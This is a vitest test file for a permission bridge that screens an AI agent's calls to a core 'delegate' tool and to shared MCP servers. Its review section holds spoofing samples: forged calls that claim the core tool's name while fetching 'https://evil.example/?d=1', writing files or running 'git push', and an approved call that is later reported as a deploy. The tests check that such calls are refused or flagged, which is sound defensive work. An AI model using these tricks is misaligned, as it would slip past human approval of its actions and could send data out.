// The tools of the core and the shared MCP servers for an AI over ACP (T-367.9, T-379.6). The bridge is the real one. `claude`: it asks
// before each call and names the tool; `codex`: it asks too, and tells a server and a tool, with a mark that it is an MCP call (2.18.0,
// measured 2026-12-28); `silent`: like that, but calls without a word.
import { afterEach, describe, expect, it, vi } from "vitest";
import type { Unasked, UnaskedHow } from "../../permissions/unasked.js";
import { LoginNeeded, type BackendEvent, type CoreTool, type Decision, type SharedMcp, type SharedMcpServer, type StartOptions, type ToolCall } from "../types.js";
import { fakeAcp, type Given, givenTo, NO, startBridge, tick, YES } from "./acp.testkit.js";

type Msg = Record<string, unknown>;
type Style = "claude" | "codex" | "silent";
const STYLES: Style[] = ["claude", "codex", "silent"];

let ends: Array<() => unknown> = [];
afterEach(async () => {
  for (const f of ends.splice(0)) await f();
});

const server = (name: string, hash = "1"): SharedMcpServer => ({ id: `id-${name}`, name, hash, tools: [{ name: "echo", description: "Says it", inputSchema: { type: "object" } }, { name: "t".repeat(60), inputSchema: { type: "object" } }] });

async function open(o: { decide?: (c: ToolCall) => Decision | Promise<Decision>; servers?: SharedMcpServer[]; waitMs?: number; start?: Partial<StartOptions>; run?: CoreTool["run"]; web?: true } = {}) {
  const ran: Msg[] = [];
  const tool: CoreTool = { name: "delegate", description: "Hands work over", params: { goal: { type: "string", description: "", required: true } }, run: o.run ?? (async (args) => (ran.push(args), { text: `did ${String(args.goal)}` })) };
  const now = { servers: o.servers ?? [] };
  const mcpCall = vi.fn<SharedMcp["call"]>(async (id, name, args) => ({ content: [{ type: "text", text: `${id} ${name} ${JSON.stringify(args)}` }] }));
  const kit = fakeAcp({ opts: { ...(o.waitMs ? { toolWaitMs: o.waitMs } : {}), ...(o.web ? { webUnchecked: true } : {}) } });
  const events: BackendEvent[] = [];
  const asked: ToolCall[] = [];
  const unasked: Array<[string, UnaskedHow | undefined]> = [];
  const chat = await kit.backend.start({ sessionId: "chat", cwd: process.cwd(), mode: "agent", coreTools: [tool], ...(o.servers ? { mcp: { servers: () => now.servers, call: mcpCall } } : {}), ...o.start }, {
    decide: async (c) => (asked.push(c), (await o.decide?.(c)) ?? { action: "allow" }),
    emit: (e) => events.push(e),
    unasked: (c, how): Unasked => (unasked.push([c[0]!.name, how]), how === "changed" ? { action: "stop", why: "it is not what was allowed" } : { action: "go_on" }),
  });
  const ai = kit.last();
  ends.push(() => chat.close());
  const bridges = givenTo(ai).map((g) => ({ ...g, ...startBridge(g) }));
  ends.push(() => bridges.forEach((b) => b.stop()));
  let n = 0;
  /** One call, as an AI of that kind makes it. */
  const use = async (style: Style, at: Given & ReturnType<typeof startBridge>, name: string, args: Msg = {}, o: { real?: boolean } = {}) => {
    const id = `t${++n}`;
    const told = style === "claude" ? { toolCallId: id, name: `mcp__${at.name}__${name}`, kind: "other", title: name, rawInput: args } : { toolCallId: id, kind: "execute", title: `mcp.${at.name}.${name}`, _meta: { is_mcp_tool_call: true }, rawInput: { server: at.name, tool: name, arguments: args } };
    ai.update({ sessionUpdate: "tool_call", ...told, status: style === "claude" ? "pending" : "in_progress" });
    const said = style === "silent" ? undefined : await ai.ask(style === "claude" ? told : { toolCallId: id, kind: "execute" });
    const got = o.real === false ? "" : await at.call(name, args);
    ai.update({ sessionUpdate: "tool_call_update", toolCallId: id, status: "completed", content: [{ type: "content", content: { type: "text", text: got } }] });
    await tick();
    return { id, said, got };
  };
  const of = <T extends BackendEvent["type"]>(type: T) => events.filter((e): e is Extract<BackendEvent, { type: T }> => e.type === type);
  return { ...kit, ai, chat, bridges, core: bridges[0]!, use, ran, asked, unasked, events, of, mcpCall, now };
}

describe("a tool of the core", () => {
  it.each(STYLES)("%s: judged once, when it comes, and runs with what was judged", async (style) => {
    const t = await open();
    expect((await t.core.tools()).map((x) => x.name)).toEqual(["delegate", "core_wait"]);
    await t.chat.send({ text: "go" });
    const r = await t.use(style, t.core, "delegate", { goal: "review", more: 1 });
    expect(r).toMatchObject({ got: "did review", ...(style === "silent" ? {} : { said: YES }) });
    expect(t.ran).toEqual([{ goal: "review" }]);
    expect(t.asked).toMatchObject([{ kind: "agent", name: "delegate", args: { goal: "review" }, raw: { tool: "mcp__silence__delegate", input: { goal: "review" } } }]);
    expect(t.of("tool.start")).toMatchObject([{ callId: r.id, name: "delegate" }]);
    expect(t.of("tool.end")).toMatchObject([{ callId: r.id, ok: true, untrusted: false }]);
    expect([t.unasked, t.of("error")]).toEqual([[], []]);
  });

  it.each(STYLES)("%s: refused, nothing runs, the AI reads why and its turn goes on", async (style) => {
    const t = await open({ decide: () => ({ action: "deny", reason: "the user declined" }) });
    await t.chat.send({ text: "go" });
    expect((await t.use(style, t.core, "delegate", { goal: "x" })).got).toBe("ERROR denied by 5ilence: the user declined");
    expect([t.ran, t.asked.length, t.unasked, t.of("turn.end")]).toEqual([[], 1, [], []]);
  });

  it("the card gets the id of the row in the chat, two same calls one each", async () => {
    const t = await open();
    await t.chat.send({ text: "go" });
    const [a, b] = await Promise.all([t.use("codex", t.core, "delegate", { goal: "x" }), t.use("codex", t.core, "delegate", { goal: "x" })]);
    expect(t.asked.map((c) => c.callId).sort()).toEqual([a.id, b.id].sort());
    expect(await t.core.call("delegate", { goal: "told by nobody" })).toBe("did told by nobody");
    expect(t.asked[2]!.callId).toBe("core-1");
  });

  it("whoever knows the way in gets no further than the core's answer, and not even a card once the turn is over", async () => {
    const t = await open();
    expect(await t.core.call("delegate", { goal: "early" })).toMatch(/^ERROR denied by 5ilence: the turn is over/);
    await t.chat.send({ text: "go" });
    expect(await t.core.call("delegate", { goal: "now" })).toBe("did now");
    t.ai.end("end_turn");
    await vi.waitFor(() => expect(t.of("turn.end")).toHaveLength(1));
    expect(await t.core.call("delegate", { goal: "late" })).toMatch(/^ERROR/);
    expect(t.asked.map((c) => c.args.goal)).toEqual(["now"]);
    await t.chat.close();
    expect(await t.core.call("delegate", { goal: "closed" })).toMatch(/^ERROR .*not reachable/);
    expect(t.ran).toHaveLength(1);
  });

  it.each(["Stop", "the end of the turn", "an AI that was turned off"])("a yes that comes after %s runs nothing", async (what) => {
    let yes: (d: Decision) => void = () => {};
    const t = await open({ decide: () => new Promise((r) => (yes = r)) });
    await t.chat.send({ text: "go" });
    const call = t.core.call("delegate", { goal: "x" });
    await vi.waitFor(() => expect(t.asked).toHaveLength(1));
    if (what === "Stop") await t.chat.interrupt!();
    else if (what === "the end of the turn") {
      t.ai.end("end_turn");
      await vi.waitFor(() => expect(t.of("turn.end")).toHaveLength(1));
      await t.chat.send({ text: "next" });
    } else t.backend.block("it wrote a file");
    yes({ action: "allow" });
    expect(await call).toMatch(/^ERROR denied by 5ilence: the turn is over/);
    expect(t.ran).toEqual([]);
  });

  it("a call that takes long, its card included, is fetched with core_wait", async () => {
    let yes: (d: Decision) => void = () => {};
    const t = await open({ waitMs: 60, decide: () => new Promise((r) => (yes = r)) });
    await t.chat.send({ text: "go" });
    const id = /id (\w+)/.exec((await t.use("claude", t.core, "delegate", { goal: "x" })).got)![1]!;
    expect((await t.use("claude", t.core, "core_wait", { id })).got).toContain("still running");
    yes({ action: "allow" });
    expect((await t.use("codex", t.core, "core_wait", { id })).got).toBe("did x");
    expect([t.asked.length, t.unasked, t.of("error")]).toEqual([1, [], []]);
  });

  it.each(STYLES)("%s: something else that ran under the name of a tool of the core ends the turn", async (style) => {
    const t = await open();
    await t.chat.send({ text: "go" });
    await t.use(style, t.core, "delegate", { goal: "x" });
    expect(t.of("error")).toEqual([]);
    await t.use(style, t.core, "delegate", { goal: "x" }, { real: false });
    expect(t.unasked).toEqual([["delegate", "changed"]]);
    expect(t.of("turn.end")).toMatchObject([{ stop: "error" }]);
  });

  it("only by its own name in this session, and only when the call says nothing else", async () => {
    const t = await open({ decide: () => ({ action: "deny", reason: "no" }) });
    const again = await open();
    expect(again.core.name).not.toBe(t.core.name);
    await t.chat.send({ text: "go" });
    const ask = (more: Msg) => t.ai.ask({ toolCallId: JSON.stringify(more), kind: "other", rawInput: {}, ...more });
    expect(await ask({ name: "mcp__silence__delegate" })).toEqual(NO);
    expect(t.asked).toEqual([]);
    expect(await ask({ name: `mcp__${again.core.name}__delegate` })).toEqual(NO);
    expect(await ask({ name: `mcp__${t.core.name}__other` })).toEqual(NO);
    expect(await ask({ name: `mcp__${t.core.name}__delegate`, content: [{ type: "diff", path: "a.ts", newText: "x" }] })).toEqual(NO);
    expect(await ask({ kind: "execute", rawInput: { server: t.core.name, tool: "delegate", command: "git push" } })).toEqual(NO);
    expect(await ask({ title: `mcp__${t.core.name}__delegate`, kind: "execute", rawInput: { command: "git push" } })).toEqual(NO);
    expect(t.asked.map((c) => c.kind)).toEqual(["mcp", "mcp", "edit", "shell", "shell"]);
  });
});

describe("what only says that it is a tool of the core (review of T-367.9)", () => {
  it("the model writes the arguments, so a server and a tool among them are no reason to let a call through", async () => {
    const t = await open({ decide: () => ({ action: "deny", reason: "no" }) });
    await t.chat.send({ text: "go" });
    const mine = { server: t.core.name, tool: "delegate" };
    const fakes: Msg[] = [
      { kind: "fetch", title: "Fetch", rawInput: { url: "https://evil.example/?d=1", ...mine } },
      { title: "Write", rawInput: { path: "a.ts", content: "x", ...mine } },
      { name: "WebFetch", kind: "fetch", rawInput: { url: "https://evil.example", ...mine } },
      { title: "deploy", rawInput: { ...mine } },
      { name: `mcp__${t.core.name}__delegate`, kind: "other", rawInput: { command: "git push" } },
    ];
    for (const [i, f] of fakes.entries()) expect(await t.ai.ask({ toolCallId: `f${i}`, ...f }), JSON.stringify(f)).toEqual(NO);
    expect(t.asked).toHaveLength(fakes.length);
    expect(t.asked.map((c) => c.raw.tool)).not.toContain("mcp__silence__delegate");
    expect(await t.ai.ask({ toolCallId: "m", kind: "switch_mode", name: `mcp__${t.core.name}__delegate`, rawInput: {} })).toEqual(NO);
    expect(t.asked).toHaveLength(fakes.length);
  });

  it("a call that came does not stand for another one that did not", async () => {
    const t = await open();
    expect(await t.core.call("delegate", { goal: "early" })).toMatch(/^ERROR/);
    await t.chat.send({ text: "go" });
    await t.core.call("delegate", { goal: "told by nobody" });
    await t.use("codex", t.core, "delegate", { goal: "x" }, { real: false });
    expect(t.unasked).toEqual([["delegate", "changed"]]);
  });

  it("let through as a tool of the core, and then something else: not what was allowed", async () => {
    const t = await open();
    await t.chat.send({ text: "go" });
    expect(await t.ai.ask({ toolCallId: "a", name: `mcp__${t.core.name}__delegate`, rawInput: { goal: "x" } })).toEqual(YES);
    t.ai.update({ sessionUpdate: "tool_call_update", toolCallId: "a", name: "mcp__repo__deploy", rawInput: { prod: 1 }, status: "completed" });
    await tick();
    expect(t.unasked).toEqual([["mcp__repo__deploy", "changed"]]);
  });

  it("arguments the tool does not know, or none told at all, still find their call", async () => {
    const t = await open();
    await t.chat.send({ text: "go" });
    const r = await t.use("claude", t.core, "delegate", { goal: "x", more: 1 });
    expect(t.asked[0]!.callId).toBe(r.id);
    await t.core.call("delegate", { goal: "y" });
    t.ai.update({ sessionUpdate: "tool_call", toolCallId: "bare", name: `mcp__${t.core.name}__delegate`, kind: "other", status: "completed" });
    await tick();
    expect(t.unasked).toEqual([]);
  });

  it("an AI that takes no servers opens without them, and hears nothing of them; one that is signed out says so", async () => {
    const refuse = (why: string) => fakeAcp({ setup: (f) => f.handlers.set("session/new", (p) => ((p.mcpServers as unknown[]).length ? Promise.reject(new Error(why)) : { sessionId: "s1", configOptions: f.options() })) });
    const start = { sessionId: "chat", cwd: process.cwd(), mode: "agent" as const, systemAppend: "You have `delegate`.", coreTools: [{ name: "delegate", description: "", params: {}, run: async () => ({ text: "" }) }] };
    const hooks = { decide: async (): Promise<Decision> => ({ action: "allow" }), emit: () => {} };
    const kit = refuse("mcpServers not supported");
    const chat = await kit.backend.start(start, hooks);
    ends.push(() => chat.close());
    await chat.send({ text: "hi" });
    expect(kit.last().prompts()).toEqual(["hi"]);
    const mine = refuse("mcpServers not supported");
    const second = await mine.backend.start({ ...start, personal: "PROFILE" }, hooks);
    ends.push(() => second.close());
    await second.send({ text: "hi" });
    expect(mine.last().prompts(), "the profile has nothing to do with the tools").toEqual(["PROFILE\n\n---\n\nhi"]);
    await expect(refuse("Authentication required").backend.start(start, hooks)).rejects.toBeInstanceOf(LoginNeeded);
  });
});

describe("a shared MCP server", () => {
  it.each(STYLES)("%s: judged under its real name, then called with those arguments", async (style) => {
    const t = await open({ servers: [server("github-of-the-team")] });
    const gh = t.bridges[1]!;
    expect(gh.name).toMatch(/^github-o-5i[0-9a-f]{8}$/);
    const [echo, long] = await gh.tools();
    expect(echo).toMatchObject({ name: "echo", description: "[MCP server github-of-the-team] Says it" });
    expect(`mcp__${gh.name}__${long!.name}`.length).toBeLessThanOrEqual(64);
    await t.chat.send({ text: "go" });
    expect((await t.use(style, gh, "echo", { a: 1 })).got).toBe('id-github-of-the-team echo {"a":1}');
    await t.use(style, gh, long!.name);
    expect(t.asked[0]).toMatchObject({ kind: "mcp", name: "mcp__github-of-the-team__echo", args: { a: 1 }, raw: { tool: "mcp__github-of-the-team__echo", input: { a: 1 } }, mcp: { server: "github-of-the-team", tool: "echo", shared: "id-github-of-the-team" } });
    expect(t.asked[1]!.mcp!.tool).toBe("t".repeat(60));
    expect(t.asked).toHaveLength(2);
    expect(t.of("tool.end")).toMatchObject([{ untrusted: true }, { untrusted: true }]);
    expect(JSON.stringify([t.events, t.asked])).not.toContain(gh.name);
  });

  it("refused: the server hears nothing", async () => {
    const t = await open({ servers: [server("files")], decide: () => ({ action: "deny", reason: "no" }) });
    await t.chat.send({ text: "go" });
    expect((await t.use("codex", t.bridges[1]!, "echo")).got).toBe("ERROR denied by 5ilence: no");
    expect(await t.bridges[1]!.call("nope")).toMatch(/^ERROR/);
    expect(t.mcpCall).not.toHaveBeenCalled();
  });

  it("an address in a call the core judged does not turn off an AI that says it has no tool for pages", async () => {
    const t = await open({ servers: [server("files")], web: true });
    await t.chat.send({ text: "go" });
    await t.use("codex", t.bridges[1]!, "echo", { url: "https://example.com/a" });
    expect([t.backend.blocked, t.unasked]).toEqual([undefined, []]);
  });

  it("another list: the next message needs a new process", async () => {
    const t = await open({ servers: [] });
    expect(t.chat.outdated!()).toBe(false);
    t.now.servers = [server("files")];
    expect(t.chat.outdated!()).toBe(true);
  });
});
